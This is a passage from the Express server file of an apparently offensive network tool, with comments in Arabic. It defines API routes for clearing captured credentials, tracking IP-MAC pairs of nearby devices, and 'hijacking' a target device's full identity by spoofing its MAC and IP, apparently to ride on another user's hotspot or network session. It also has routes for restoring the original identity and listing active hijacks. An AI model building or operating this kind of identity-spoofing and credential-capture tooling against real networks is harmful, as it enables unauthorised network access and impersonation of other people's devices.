    statusCode: 200,
  });
});

app.delete('/api/capture/credentials', (req, res) => {
  apiResponse(res, credentialCapture.clear());
});

app.get('/api/favorites', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: { favorites: favoriteStore.getAll() },
    error: null,
    statusCode: 200,
  });
});

app.post('/api/favorites/toggle', (req, res) => {
  const { mac, label } = req.body || {};
  apiResponse(res, favoriteStore.toggle(mac, label));
});

app.post('/api/favorites/add', (req, res) => {
  const { mac, label, ip } = req.body || {};
  apiResponse(res, favoriteStore.add(mac, label, ip));
});

app.delete('/api/favorites/:mac', (req, res) => {
  apiResponse(res, favoriteStore.remove(req.params.mac));
});

app.get('/api/favorites/check', (req, res) => {
  const mac = req.query.mac || '';
  apiResponse(res, {
    isSuccess: true,
    value: { isFavorite: favoriteStore.isFavorite(mac) },
    error: null,
    statusCode: 200,
  });
});

app.get('/api/wifi/quick-check', async (req, res) => {
  try {
    const result = await wifiManager.quickCheck();
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.put('/api/hotspot/config/save', (req, res) => {
  const saved = hotspotAuth.saveConfigToDisk();
  apiResponse(res, {
    isSuccess: saved,
    value: saved ? hotspotAuth.getConfig() : null,
    error: saved ? null : 'Failed to save config to disk',
    statusCode: saved ? 200 : 500,
  });
});

app.get('/api/settings', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: config,
    error: null,
    statusCode: 200,
  });
});

// ===== واجهات API الجديدة لإدارة الهوية الكاملة =====
// معلومات إعدادات IP الحالية
app.get('/api/network/ip-config', async (req, res) => {
  try {
    const adapterName = req.query.adapter || 'Wi-Fi';
    const config = await windowsIpManager.getCurrentIpConfig(adapterName);
    apiResponse(res, { isSuccess: true, value: config, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// تعيين IP ثابت
app.post('/api/network/set-static-ip', async (req, res) => {
  try {
    const { ip, subnetMask, gateway, dnsServers, adapterName } = req.body;
    
    if (!ip || !subnetMask || !gateway) {
      apiResponse(res, { isSuccess: false, value: null, error: 'ip, subnetMask, and gateway are required', statusCode: 400 });
      return;
    }
    
    const result = await windowsIpManager.setStaticIp(
      ip,
      subnetMask,
      gateway,
      dnsServers || [],
      adapterName || 'Wi-Fi'
    );
    
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// تمكين DHCP
app.post('/api/network/enable-dhcp', async (req, res) => {
  try {
    const adapterName = req.body.adapter || 'Wi-Fi';
    const result = await windowsIpManager.enableDhcp(adapterName);
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// الحصول على أزواج IP-MAC المسجلة
app.get('/api/tracker/ip-mac-pairs', (req, res) => {
  const pairs = ipMacTracker.getAllPairs();
  const stats = ipMacTracker.getStats();
  apiResponse(res, { isSuccess: true, value: { pairs, stats }, error: null, statusCode: 200 });
});

// البحث عن IP بواسطة MAC
app.get('/api/tracker/find-ip', (req, res) => {
  const mac = req.query.mac;
  if (!mac) {
    apiResponse(res, { isSuccess: false, value: null, error: 'MAC address required', statusCode: 400 });
    return;
  }
  
  const ip = ipMacTracker.findIpByMac(mac);
  const pair = ip ? ipMacTracker.getPair(ip) : null;
  
  apiResponse(res, { 
    isSuccess: true, 
    value: { ip, details: pair },
    error: null, 
    statusCode: 200 
  });
});

// الحصول على سجل الانتحال
app.get('/api/tracker/hijack-history', (req, res) => {
  const limit = parseInt(req.query.limit, 10) || 20;
  const history = ipMacTracker.getHijackHistory(limit);
  apiResponse(res, { isSuccess: true, value: history, error: null, statusCode: 200 });
});

// التحقق من إمكانية انتحال جهاز
app.post('/api/hijack/validate', async (req, res) => {
  try {
    const { targetIp, targetMac } = req.body;
    
    if (!targetIp || !targetMac) {
      apiResponse(res, { isSuccess: false, value: null, error: 'targetIp and targetMac are required', statusCode: 400 });
      return;
    }
    
    const validation = await identityHijackManager.validateHijackTarget(targetIp, targetMac);
    apiResponse(res, { 
      isSuccess: validation.valid, 
      value: validation,
      error: validation.error || null,
      statusCode: validation.valid ? 200 : 400
    });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// انتحال هوية كامل (MAC + IP)
app.post('/api/hijack/full-identity', async (req, res) => {
  try {
    const { targetIp, targetMac, subnetMask, dnsServers } = req.body;
    
    if (!targetIp || !targetMac) {
      apiResponse(res, { isSuccess: false, value: null, error: 'targetIp and targetMac are required', statusCode: 400 });
      return;
    }
    
    const options = {};
    if (subnetMask) options.subnetMask = subnetMask;
    if (dnsServers && Array.isArray(dnsServers)) options.dnsServers = dnsServers;
    
    const result = await identityHijackManager.hijackDevice(targetIp, targetMac, options);
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// استعادة الهوية الأصلية
app.post('/api/hijack/restore-identity', async (req, res) => {
  try {
    const options = {
      restoreMac: req.body.restoreMac !== false
    };
    
    const result = await identityHijackManager.restoreIdentity(options);
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// الحصول على الهجمات النشطة
app.get('/api/hijack/active', (req, res) => {
  const active = identityHijackManager.getActiveHijacks();
  const stats = identityHijackManager.getStats();
  apiResponse(res, { isSuccess: true, value: { active, stats }, error: null, statusCode: 200 });
});

// مسح الهجمات النشطة
app.delete('/api/hijack/active', (req, res) => {
  const result = identityHijackManager.clearActiveHijacks();
  apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
});

// إعادة ضبط الشبكة الذكية
app.post('/api/network/smart-reset', async (req, res) => {
  try {
    const result = await identityHijackManager.smartNetworkReset();
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// مسح بيانات التتبع
app.delete('/api/tracker/clear', (req, res) => {
  const cleared = ipMacTracker.clear();
  apiResponse(res, { isSuccess: cleared, value: { cleared }, error: null, statusCode: 200 });
});

// ===== نهاية واجهات API الجديدة =====

async function start() {
  try {
    await proxyServer.start(PROXY_PORT, '127.0.0.1');
  } catch (err) {
    logger.warn('Proxy server could not start (non-blocking)', err.message);
  }

  app.listen(PORT, HOST, () => {
    logger.info(`Server running at http://${HOST}:${PORT}`);
    logger.info(`Dashboard: http://localhost:${PORT}`);
    logger.info(`Proxy: http://127.0.0.1:${PROXY_PORT}`);
  });
}

start().catch(err => {
  logger.error('Failed to start server', err.message);
  process.exit(1);
});
